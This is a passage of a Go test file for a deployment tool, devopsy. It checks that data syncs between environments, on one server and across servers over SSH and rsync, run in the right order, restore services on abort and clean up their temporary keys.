	if code != 0 || !strings.Contains(out, "into @devopsy@uno:dev, same server") || strings.Contains(ssh, "HostKeyAlias=devopsy-sync-") || strings.Contains(docker, "-daemon") {
		t.Fatalf("one server, two names (%d):\n%s\n%s", code, out, ssh)
	}
	if got := readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")); got != "from prod\n" {
		t.Errorf("not copied: %q\n%s", got, docker)
	}
	if left, _ := filepath.Glob(s.sshLog + ".shm.one/devopsy-same.*"); len(left) != 0 {
		t.Errorf("the marker stayed: %v", left)
	}
	// Another user on that machine is not asked: root would read the marker, and a sync
	// between two users of one machine goes as between servers.
	scripts := filepath.Join(t.TempDir(), "scripts")
	s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one", "FAKE_SSH_SCRIPTS=" + scripts}, "@root@uno:dev", "--release")
	if _, ssh := s.logs(); strings.Contains(readString(scripts), "/m 2>/dev/null") || strings.Contains(readString(scripts), "mkdir -m 700") || !strings.Contains(ssh, " root@uno") {
		t.Errorf("another user's address probed:\n%s\n%s", ssh, readString(scripts))
	}
}

// Across servers: no agent anywhere, the parent's server reaching the
// child's with a key made for the sync, which the child's side authorized
// for that sync's requests alone and removes once it decided; an rsync
// daemon on the parent's with no network, its stream carried by the
// receive's sessions, none forwarding anything, and the daemon removed.
func TestSyncDifferentHosts(t *testing.T) {
	t.Parallel()
	s, host := activitySetup(t)
	s.releaseProd(nil)
	env := []string{"DEVOPSY_SERVER_PROD=devopsy@one"}
	agent := env
	// A child behind a jump host is out of the parent's reach.
	if out, code := s.run(append(agent, "FAKE_PROXYJUMP=bastion"), "@devopsy@two:dev", "--release"); code == 0 || !strings.Contains(out, "relay through "+vocab.Operator.Noun+" is not supported yet") {
		t.Fatalf("proxyjump (%d):\n%s", code, out)
	}
	s.logs()

	// A daemon an earlier push from prod left (its devopsy killed
	// outright) goes before this push starts its own.
	write(t, s.log+".shop-prod", "FAKE_LEFT=old-daemon:shop-prod:source\n", 0o644)
	// So does a key a push killed outright left.
	leftKey := filepath.Join(s.root, "shop", "prod", ".devopsy-sync-key.1762600000.000001", "key")
	write(t, leftKey, "an old key\n", 0o600)
	scripts := filepath.Join(t.TempDir(), "scripts")
	out, code := s.run(append(agent, "FAKE_SSH_SCRIPTS="+scripts), "@devopsy@two:dev", "--release")
	docker, ssh := s.logs()
	// The private half travels on the push's stdin only: in no session's
	// command line (which every user of a server sees), the holder's
	// public half and the child's host keys aside.
	if got := readString(scripts); strings.Contains(got, "PRIVATE KEY") || !strings.Contains(got, remote.SyncKeyEnv+"=") || !strings.Contains(got, remote.SyncHostKeysEnv+"=") || !strings.Contains(got, "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEuaxIKUCdcH/5b0njntAmDSby4e2SdCbfB+x/kDNl8g,") {
		t.Errorf("the sync's key in the sessions' scripts:\n%s", got)
	}
	if rm, run := strings.Index(docker, "rm -f old-daemon"), strings.Index(docker, "run --rm -d --network none --name devopsy-sync-"); rm < 0 || run < rm {
		t.Errorf("the stale daemon not removed before the push's own:\n%s", docker)
	}
	if code != 0 || !strings.Contains(out, "from devopsy@one to devopsy@two") || !strings.Contains(out, "deploy in shop-dev parent=prod devopsy@one:prod") {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	if got := readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")); got != "from prod\n" {
		t.Errorf("not copied: %q\n%s", got, docker)
	}
	// One op on both servers: the release on the child, naming its parent, and the push on the
	// parent, naming its child, the op the sync's id (its key's).
	ops := map[string]string{}
	for _, l := range activityLines(t, host) {
		switch {
		case l.Kind == activity.KindRelease && l.Phase == activity.PhaseStart && l.Env == "shop/dev":
			ops["release"] = l.Op + " " + l.Parent
		case l.Kind == activity.KindPush && l.Phase == activity.PhaseEnd:
			ops["push"] = l.Op + " " + l.Child + " " + l.Result
		}
	}
	if m := regexp.MustCompile(`devopsy-sync-key\.([0-9]+\.[0-9a-f]{6})/key`).FindStringSubmatch(ssh); m == nil || ops["release"] != m[1]+" devopsy@one:prod" || ops["push"] != m[1]+" devopsy@two:dev ok" {
		t.Errorf("the sync's lines on both servers: %q, its id %q", ops, m)
	}
	// The parent's marker (TestSyncOneServerTwoNames) goes with its push.
	if left, _ := filepath.Glob(s.sshLog + ".shm.one/devopsy-same.*"); len(left) != 0 {
		t.Errorf("the marker stayed on the parent's server: %v", left)
	}
	// The receive's sessions carry rsync's stream themselves: none forwards anything.
	var receive string
	for _, line := range strings.Split(ssh, "\n") {
		if strings.HasPrefix(line, " -o ClearAllForwardings=yes -o ForwardAgent=no -o BatchMode=yes -i ") {
			receive = line
		}
	}
	if strings.Contains(ssh, " -R ") || strings.Contains(ssh, "ExitOnForwardFailure") {
		t.Errorf("a forward:\n%s", ssh)
	}
	if strings.Contains(ssh, "ForwardAgent=yes") || strings.Contains(ssh, "PRIVATE KEY") {
		t.Errorf("an agent forwarded, or the key on a command line:\n%s", ssh)
	}
	// The parent's sessions to the child: the sync's key alone, the
	// child's host key checked under the sync's alias against what its
	// holder sent, no agent, no password prompt, a short connect timeout.
	keyDir := filepath.Join(s.root, "shop", "prod", ".devopsy-sync-key.")
	childSSH := `-o ForwardAgent=no -o BatchMode=yes -i ` + regexp.QuoteMeta(keyDir) + `([0-9]+\.[0-9a-f]{6})/key -o IdentitiesOnly=yes -o HostKeyAlias=devopsy-sync-([0-9]+\.[0-9a-f]{6}) -o UserKnownHostsFile=` + regexp.QuoteMeta(keyDir) + `[0-9.a-f]+/known_hosts -o GlobalKnownHostsFile=/dev/null -o StrictHostKeyChecking=yes -o ConnectTimeout=30 -o ServerAliveInterval=15 -o ServerAliveCountMax=3`
	if m := regexp.MustCompile(`-o ClearAllForwardings=yes ` + childSSH + ` -T -p 22 devopsy@two$`).FindStringSubmatch(receive); m == nil || m[1] != m[2] {
		t.Errorf("receive session: %q\n%s", receive, ssh)
	}
	// Once decided, the key is gone from the child, and its files from
	// the parent.
	if got := readString(filepath.Join(filepath.Dir(s.root), ".ssh", "authorized_keys")); strings.Contains(got, "devopsy-sync-") {
		t.Errorf("the sync's key stayed on the child:\n%s", got)
	}
	if left, _ := filepath.Glob(keyDir + "*"); len(left) != 0 {
		t.Errorf("x on the parent: %v", left)
	}
	// Every session of the release bounds its connection and keeps itself
	// alive: the upload, the holder, the push, the push's look at the
	// child's services and its util image (--sync-exec), the receive, the
	// log's save, and the read of the parent's variables (an unreachable
	// parent fails in seconds).
	keep := "-o ConnectTimeout=30 -o ServerAliveInterval=15 -o ServerAliveCountMax=3"
	if n := strings.Count(ssh, "\n"); strings.Count(ssh, keep) != n || n < 8 || !strings.Contains(ssh, keep+" -T devopsy@two\n") || !regexp.MustCompile(childSSH+` -T -p 22 devopsy@two\n`).MatchString(ssh) {
		t.Errorf("keepalive on upload, holder, push, exec, receive and the log's save:\n%s", ssh)
	}
	for _, want := range []string{"-daemon --label devopsy.env=shop-prod --label devopsy.task=source -v " + s.mnt("prod") + ":/mnt:ro", "RSYNCD_CONF=uid = 0\ngid = 0\nuse chroot = yes\nread only = yes\n[db]\npath = /mnt/db\n[storage]\npath = /mnt/storage\n", "run --rm -d --network none --name devopsy-sync-", "exec -i cid123 rsync --server --daemon --config=/tmp/rsyncd.conf .\n", "-receive --label devopsy.env=shop-dev --label devopsy.task=sync-", " --network none -v " + s.mnt("dev") + "/db:/mnt/db devopsy.internal/util:5 sh -c ", "rsync -a --no-D --delete --numeric-ids --modify-window=-1 --sparse " + mapOf("dev") + " devopsy::db/ /mnt/db/\n", mapOf("dev") + " devopsy::storage/ /mnt/storage/\n", " rm -f cid123"} {
		if !strings.Contains(docker, want) {
			t.Errorf("missing %q in:\n%s", want, docker)
		}
	}
	// Both servers get the util image ready before using it: the push
	// in Go, the child's through devopsy --util-image before the parent
	// stops anything (a weekly rebuild would lengthen its downtime), and
	// each receive's again, db's and storage's.
	check := "image inspect -f {{.Id}} {{.Created}} devopsy.internal/util:5\n"
	if n := strings.Count(docker, check); n != 4 {
		t.Errorf("the util image checked %d times, want 4 (push, the child's before the stop, each receive):\n%s", n, docker)
	}
	first := strings.Index(docker, check)
	second := strings.Index(docker[first+len(check):], check) + first + len(check)
	if stop := strings.Index(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" stop"); stop < 0 || second > stop {
		t.Errorf("the child's util image checked after the parent stopped:\n%s", docker)
	}
	// Vanished files across servers: the receive script goes on too.
	s.logs()
	if out, code := s.run(append(agent, "FAIL_RSYNC=24"), "@devopsy@two:dev", "--sync", "--yes"); code != 0 || strings.Count(out, "some files vanished during the copy") != 2 || !strings.Contains(out, "deploy in shop-dev") {
		t.Errorf("vanished files across servers (%d):\n%s", code, out)
	}
	s.logs()
	// An entry the child's labels own (its list says so) lands as its
	// owner's (--chown), whatever the parent's files are; the rest keep
	// theirs.
	write(t, s.log+".shop-dev", "FAKE_APP_OWNER=10001:10001\n", 0o644)
	out, code = s.run(agent, "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	os.Remove(s.log + ".shop-dev")
	if code != 0 || !strings.Contains(docker, "--numeric-ids --modify-window=-1 --sparse --chown=10001:10001 devopsy::storage/ /mnt/storage/") || !strings.Contains(docker, "--numeric-ids --modify-window=-1 --sparse "+mapOf("dev")+" devopsy::db/ /mnt/db/") {
		t.Errorf("an owned entry across servers (%d):\n%s\n%s", code, out, docker)
	}

	// A failed sync leaves no key either, on the child or the parent.
	authorized := filepath.Join(filepath.Dir(s.root), ".ssh", "authorized_keys")
	if got := readString(authorized); strings.Contains(got, "devopsy-sync-") {
		t.Errorf("a failed sync's key stayed on the child:\n%s", got)
	}
	if left, _ := filepath.Glob(keyDir + "*"); len(left) != 0 {
		t.Errorf("a failed sync's key stayed on the parent: %v", left)
	}
	// A child with no host keys to send: refused before anything stops.
	out, code = s.run(append(agent, remote.HostKeysDirEnv+"="+t.TempDir()), "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "no ssh_host_*_key.pub in ") || strings.Contains(docker, " stop ") || strings.Contains(out, "copying @") {
		t.Fatalf("no host keys (%d):\n%s\n%s", code, out, docker)
	}
	// A key the child cannot authorize: the holder brings back what it
	// stopped, and the push never starts.
	if err := os.Remove(authorized); err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	if err := os.RemoveAll(filepath.Dir(authorized)); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Dir(authorized), "not a directory\n", 0o644)
	out, code = s.run(agent, "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	os.Remove(filepath.Dir(authorized))
	if code == 0 || !strings.Contains(out, "authorizing the sync's key failed") || strings.Contains(out, "copying @") || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start db") {
		t.Fatalf("a key the child could not authorize (%d):\n%s\n%s", code, out, docker)
	}
	// A copy that fails across servers (its rsync, on the child) aborts the sync, its
	// daemon removed: last, since the child's data stays partial after it.
	out, code = s.run(append(agent, "FAIL_RSYNC=3"), "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "half copied") || !strings.Contains(docker, " rm -f cid123") {
		t.Fatalf("a failed copy (%d):\n%s\n%s", code, out, docker)
	}
}

// A push that fails aborts: the child's services are restored, its run
// step skipped.
func TestSyncAbort(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	// The parent's stop fails, before anything is written: what it
	// stopped comes back, and so does the child. --yes is only the
	// prompt's: no session gets the images' acceptance.
	os.Remove(s.sshLog + ".yes")
	out, code := s.run([]string{"FAIL_STOP=shop-prod"}, "@dev", "--sync", "--yes")
	if yes, _ := os.ReadFile(s.sshLog + ".yes"); len(yes) != 0 {
		t.Errorf("sessions with the images' acceptance from --yes: %q", yes)
	}
	docker, _ := s.logs()
	if code != 1 || !strings.Contains(out, "aborting the sync") || !strings.Contains(out, "before writing anything") {
		t.Fatalf("parent's stop fails (%d):\n%s", code, out)
	}
	rest := docker
	for _, want := range []string{"shop-prod compose", "stop db", "shop-prod compose", "start db", "shop-dev compose", "start db"} {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("parent not restored, missing %q in order:\n%s", want, docker)
		}
		rest = rest[i+len(want):]
	}

	// The rsync fails: the child's data is a partial copy, its stopped
	// services stay down (app with db, which it depends on), the parent's
	// come back.
	out, code = s.run([]string{"FAIL_RSYNC=23"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 1 || !strings.Contains(out, "aborting the sync") || !strings.Contains(out, "the copy was cut") || !strings.Contains(out, "db and app stay down") || strings.Contains(out, "deploy in shop-dev") {
		t.Fatalf("abort (%d):\n%s", code, out)
	}
	rest = docker
	for _, want := range []string{"shop-dev compose", "stop db", "shop-prod compose", "start db"} {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order:\n%s", want, docker)
		}
		rest = rest[i+len(want):]
	}
	if strings.Contains(rest, "start db") {
		t.Errorf("the child restored on a partial copy:\n%s", docker)
	}
	if s.current("dev") == "" {
		t.Error("an aborted sync changed current")
	}
	if !fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Error("not marked as a partial copy")
	}

	// Nothing runs on it but a sync: a release and a rollback refuse, a
	// sync from it too.
	if out, code := s.run(nil, "@dev", "--release"); code == 0 || !strings.Contains(out, "did not complete") {
		t.Errorf("a release on a partial copy (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--rollback"); code == 0 || !strings.Contains(out, "did not complete") {
		t.Errorf("a rollback on a partial copy (%d):\n%s", code, out)
	}
	if status, code := s.run(nil, "@dev", "--status"); code != statusWarned || !strings.Contains(status, "did not complete") {
		t.Errorf("--status (%d):\n%s", code, status)
	}
	s.logs()

	// An abort that writes nothing leaves it so.
	if out, code := s.run([]string{"FAIL_STOP=shop-prod"}, "@dev", "--sync", "--yes"); code != 1 || !strings.Contains(out, "db and app stay down") {
		t.Errorf("an abort on a partial copy (%d):\n%s", code, out)
	}
	if docker, _ := s.logs(); strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start") {
		t.Errorf("the child restored on a partial copy:\n%s", docker)
	}

	// A sync that completes brings it back.
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || !strings.Contains(out, "deploy in shop-dev") || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start db") || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Fatalf("a complete sync (%d):\n%s\n%s", code, out, docker)
	}
}

// A copy that completed, after which the parent cannot start its stopped
// services again: the child goes on (its data is complete), but the
// command fails, since the parent's database is left down.
func TestSyncParentRestoreFails(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	write(t, filepath.Join(s.dot, "capabilities", "data", "finish"), "#!/bin/sh\necho \"finish $1 $2\"\n", 0o755)
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("prod with the hook (%d):\n%s", code, out)
	}
	s.logs()
	out, code := s.run([]string{"FAIL_START=shop-prod"}, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	// Both sides hear what the copy did: it completed.
	if !strings.Contains(out, "finish parent go") || strings.Contains(out, "finish parent abort") {
		t.Errorf("the parent's finish word, the copy complete:\n%s", out)
	}
	if !strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" start db") || !strings.Contains(out, "the copy had completed: going on with it") {
		t.Fatalf("the parent's start not tried, or the child did not go on (%d):\n%s\n%s", code, out, docker)
	}
	if code == 0 {
		t.Errorf("the parent's db left down, and the sync exits 0:\n%s", out)
	}
}

// A push's copy order: the parent is never down through an import, the
// child's last write is the one its holder waits for, and from a clone the
// rsync comes last, the exports before the start only when what is stopped
// must be of one moment with them.
func TestCopyOrder(t *testing.T) {
	t.Parallel()
	files, export, start, imports := copyStep{do: copyFilesStep}, copyStep{do: exportStep}, copyStep{do: startStep}, copyStep{do: importStep}
	last := func(s copyStep) copyStep { s.last = true; return s }
	for _, c := range []struct {
		name                  string
		cloned, held, streams bool
		want                  []copyStep
	}{
		{"files alone", false, false, false, []copyStep{last(files), export, start, last(imports)}},
		{"held makes no difference without a clone", false, true, false, []copyStep{last(files), export, start, last(imports)}},
		{"files and streams", false, false, true, []copyStep{files, export, start, last(imports)}},
		{"a clone, held", true, true, true, []copyStep{export, start, imports, last(files)}},
		{"a clone, not held", true, false, true, []copyStep{start, {do: exportStep, nothingStopped: true}, imports, last(files)}},
	} {
		if got := copyOrder(c.cloned, c.held, c.streams); !slices.Equal(got, c.want) {
			t.Errorf("%s: %+v, want %+v", c.name, got, c.want)
		}
	}
}

// A failing finish parent abort is said by devopsy too, naming its word:
// the sync has failed already, and the hook's own failure must not pass
// without a line.
func TestSyncParentFinishAbortFails(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "capabilities", "data", "finish"), "#!/bin/sh\n[ \"$1 $2\" != \"parent abort\" ] || exit 7\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	out, code := s.run([]string{"FAIL_RSYNC=23"}, "@dev", "--sync", "--yes")
	if code == 0 || !strings.Contains(out, "the data capability's finish parent abort: exit status 7") {
		t.Errorf("a failing finish parent abort (%d):\n%s", code, out)
	}
}

// Stream services: the parent's export spooled into the child's
// directory, the child's import reading it once the export exited 0, in
// depends_on order; the hooks on both sides with their side and lists;
// the child's commands run as the child, without the parent's environment.
// The parent's services start again once every stream is exported,
// before the child's imports: an import that then fails leaves the child
// partial, marked, its stopped services down, and the parent running,
// never stopped again for it.
func TestSyncImportFailsAfterParentStarts(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1\"\n", 0o755)
	// The child's hooks get a clean environment, HOME kept.
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n[ ! -e \"$HOME/fail-import-$1\" ] || exit 3\necho \"import $1 into $COMPOSE_PROJECT_NAME\"\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	s.logs()
	s.labels("FAKE_APP=stream\nFAKE_DB=stream+own")
	home := filepath.Dir(s.sshLog)
	write(t, filepath.Join(home, "fail-import-app"), "", 0o644)
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	if code == 0 || !fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Fatalf("an import that fails (%d), marked %v:\n%s", code, fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)), out)
	}
	rest := out
	for _, want := range []string{"devopsy: exporting db", "devopsy: exporting app", "devopsy: starting db and app", "import db into shop-dev", "import app: exit status 3"} {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order:\n%s", want, out)
		}
		rest = rest[i+len(want):]
	}
	// The parent ran on from its start: nothing of it stopped since.
	start := strings.LastIndex(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" start db app")
	if start < 0 || strings.Contains(docker[start:], "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" stop") || strings.TrimSpace(readString(s.log+".stopped.shop-prod")) != "" {
		t.Errorf("the parent not running after the child's import failed:\n%s", docker)
	}
}

func TestSyncCapability(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "prepare"), "#!/bin/sh\necho \"prepare $1 in $COMPOSE_PROJECT_NAME volumes=$DEVOPSY_DATA_VOLUMES custom=$DEVOPSY_DATA_CUSTOM stop=$DEVOPSY_DATA_STOP from=$DEVOPSY_SYNC_FROM_TARGET to=$DEVOPSY_SYNC_TO_TARGET\"\n[ \"${FAIL_PREPARE:-}\" != \"$1\" ]\n", 0o755)
	write(t, filepath.Join(caps, "finish"), "#!/bin/sh\necho \"finish $1 $2 in $COMPOSE_PROJECT_NAME\"\n", 0o755)
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1 from $COMPOSE_PROJECT_NAME pw=$DB_PASSWORD\"\nif [ \"${FAIL_EXPORT:-}\" = \"$1\" ]; then exit 3; fi\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\necho \"import $1 into $COMPOSE_PROJECT_NAME pw=$DB_PASSWORD from=$DEVOPSY_SYNC_FROM_TARGET: $(cat)\"\n", 0o755)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "DB_PASSWORD=parent-secret\n", 0o644)
	write(t, filepath.Join(s.root, "shop", "dev", "shared", ".env"), "DB_PASSWORD=child-secret\n", 0o644)
	spool := filepath.Join(s.root, "shop", "dev", ".devopsy-sync.stream.db")
	inOrder := func(name, out string, code int, want ...string) {
		t.Helper()
		rest := out
		for _, w := range want {
			i := strings.Index(rest, w)
			if i < 0 {
				t.Fatalf("%s: missing %q in order (%d):\n%s", name, w, code, out)
			}
			rest = rest[i+len(w):]
		}
	}

	out, code := s.run(nil, "@dev", "--release", "--", "x")
	if code == 0 {
		t.Fatalf("--release with arguments (%d):\n%s", code, out)
	}
	// db is a stream: rsync for app's storage, then db exported into the
	// child's spool and imported there, with each side's own secrets; the
	// child's db brought up before its import. Hooks on both sides.
	s.labels("FAKE_DB=stream")
	out, code = s.run(nil, "@dev", "--release")
	docker, _ := s.logs()
	if code != 0 {
		t.Fatalf("stream (%d):\n%s", code, out)
	}
	inOrder("stream", out, code, "prepare child in shop-dev volumes=app custom=db stop= from=devopsy@one:prod to=devopsy@one:dev", "devopsy: copying",
		"prepare parent in shop-prod volumes=app custom=db stop= from=devopsy@one:prod to=devopsy@one:dev", "rsync mnt/storage", "devopsy: exporting db",
		"import db into shop-dev pw=child-secret from=devopsy@one:prod: dump of db from shop-prod pw=parent-secret", "finish parent go in shop-prod", "finish child go in shop-dev", "deploy in shop-dev")
	if strings.Contains(docker, "stop db") || strings.Contains(docker, "/src/db/") || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" up -d --wait db") {
		t.Errorf("stream docker:\n%s", docker)
	}
	if _, err := os.Stat(spool); err == nil {
		t.Errorf("the spool stays")
	}
	// --log shows the copy in its place: the server's own log starts
	// after the sync, at the run step.
	out, code = s.run(nil, "@dev", "--log")
	inOrder("--log", out, code, "prepare child in shop-dev", "devopsy: copying", "rsync mnt/storage", "finish child go in shop-dev", "deploy in shop-dev")

	// Two streams, db stopped (own) and app with it (it depends on db):
	// in depends_on order, both exported with the parent's stopped, the
	// parent started, then both imported, neither brought up for its
	// import (no exception for streams): the parent is never down
	// through the child's load.
	s.labels("FAKE_APP=stream\nFAKE_DB=stream+own")
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 {
		t.Fatalf("two streams (%d):\n%s", code, out)
	}
	inOrder("two streams", out, code, "prepare child in shop-dev volumes= custom=db app stop=db app", "devopsy: stopping db (own) and app (depends on db)", "devopsy: copying", "devopsy: stopping db (own) and app (depends on db)", "devopsy: exporting db", "devopsy: exporting app", "devopsy: starting db and app", "import db into shop-dev", "import app into shop-dev", "devopsy: starting db and app", "deploy in shop-dev")
	if strings.Contains(docker, "up -d --wait") || strings.Contains(out, "rsync mnt/") {
		t.Errorf("two streams docker:\n%s", docker)
	}
	// app import, db a stream that runs: app down on the child for the
	// import only, db brought up for its own without its dependencies.
	s.labels("FAKE_APP=stream+import\nFAKE_DB=stream")
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 {
		t.Fatalf("an import app (%d):\n%s", code, out)
	}
	inOrder("an import app", out, code, "prepare child in shop-dev volumes= custom=db app stop=app", "devopsy: stopping app (import)", "devopsy: copying", "prepare parent in shop-prod volumes= custom=db app stop= ", "import db into shop-dev", "import app into shop-dev", "devopsy: starting app", "deploy in shop-dev")
	if strings.Count(out, "devopsy: stopping") != 1 || !strings.Contains(docker, "up -d --wait --no-deps db") || strings.Contains(docker, "--wait --no-deps app") {
		t.Errorf("an import app docker:\n%s\n%s", out, docker)
	}

	// An export that fails is never imported: the sync aborts, the
	// spool goes, the parent finishes abort; the rsync before it wrote,
	// so the child finishes partial, until a sync completes.
	s.labels("FAKE_DB=stream")
	out, code = s.run([]string{"FAIL_EXPORT=db"}, "@dev", "--sync", "--yes")
	s.logs()
	if code == 0 || !strings.Contains(out, "export db: exit status 3: nothing imported") || strings.Contains(out, "import db into") || strings.Contains(out, "deploy in shop-dev") ||
		!strings.Contains(out, "finish parent abort in shop-prod") || !strings.Contains(out, "finish child partial in shop-dev") {
		t.Errorf("failing export (%d):\n%s", code, out)
	}
	if _, err := os.Stat(spool); err == nil {
		t.Errorf("the spool of a failed export stays")
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || !strings.Contains(out, "finish child go in shop-dev") {
		t.Fatalf("a complete sync after (%d):\n%s", code, out)
	}
	s.logs()

	// A failing prepare aborts before anything stops on its side: on the
	// child, before the parent starts; on the parent, before its own.
	s.labels("")
	out, code = s.run([]string{"FAIL_PREPARE=child"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || strings.Contains(out, "devopsy: copying") || strings.Contains(docker, "stop db") || !strings.Contains(out, "finish child abort in shop-dev") || strings.Contains(out, "deploy in shop-dev") {
		t.Errorf("failing prepare child (%d):\n%s\n%s", code, out, docker)
	}
	out, code = s.run([]string{"FAIL_PREPARE=parent"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" stop db") || !strings.Contains(out, "finish parent abort in shop-prod") ||
		!strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start db") {
		t.Errorf("failing prepare parent (%d):\n%s\n%s", code, out, docker)
	}

	// Across servers the export goes into the child's spool through an
	// SSH session of the parent's (cat), then the import there.
	s.labels("FAKE_DB=stream")
	across := []string{"DEVOPSY_SERVER_PROD=devopsy@one"}
	out, code = s.run(across, "@devopsy@two:dev", "--sync", "--yes")
	_, ssh := s.logs()
	if code != 0 || !strings.Contains(out, "import db into shop-dev pw=child-secret from=devopsy@one:prod: dump of db from shop-prod pw=parent-secret") {
		t.Fatalf("stream across servers (%d):\n%s", code, out)
	}
	if n := len(regexp.MustCompile(`-o ClearAllForwardings=yes -o ForwardAgent=no -o BatchMode=yes -i \S+/key -o IdentitiesOnly=yes -o HostKeyAlias=devopsy-sync-\S+ .* -T -p 22 devopsy@two\n`).FindAllString(ssh, -1)); n != 5 {
		t.Errorf("the child's list, its util image, app's storage received, the spool's cat and the import, each a session:\n%s", ssh)
	}
	if _, err := os.Stat(spool); err == nil {
		t.Errorf("the spool stays across servers")
	}
	out, code = s.run(append(across, "FAIL_EXPORT=db"), "@devopsy@two:dev", "--sync", "--yes")
	s.logs()
	if code == 0 || strings.Contains(out, "import db into") || !strings.Contains(out, "finish child partial") {
		t.Errorf("failing export across servers (%d):\n%s", code, out)
	}
	if _, err := os.Stat(spool); err == nil {
		t.Errorf("the spool of a failed export stays across servers: the child's abort removes it")
	}

	// A stream needs an import on the child, checked before anything
	// stops anywhere, and an export on the parent, before anything stops
	// there.
	childImport := filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "capabilities", "data", "import")
	if err := os.Rename(childImport, childImport+".off"); err != nil {
		t.Fatal(err)
	}
	s.labels("FAKE_DB=stream+own")
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "db labeled devopsy.data.copy=custom: the child's release needs an executable .devopsy/capabilities/data/import") || strings.Contains(docker, "stop db") || strings.Contains(out, "devopsy: copying") || strings.Contains(out, "prepare child") {
		t.Errorf("no import on the child (%d):\n%s\n%s", code, out, docker)
	}
	if err := os.Rename(childImport+".off", childImport); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "capabilities", "data", "export")); err != nil {
		t.Fatal(err)
	}
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "db labeled devopsy.data.copy=custom: the parent's release needs an executable .devopsy/capabilities/data/export") ||
		strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" stop") || strings.Contains(out, "prepare parent") {
		t.Errorf("no export on the parent (%d):\n%s\n%s", code, out, docker)
	}

	// The hidden flags only run inside a push.
	s.labels("")
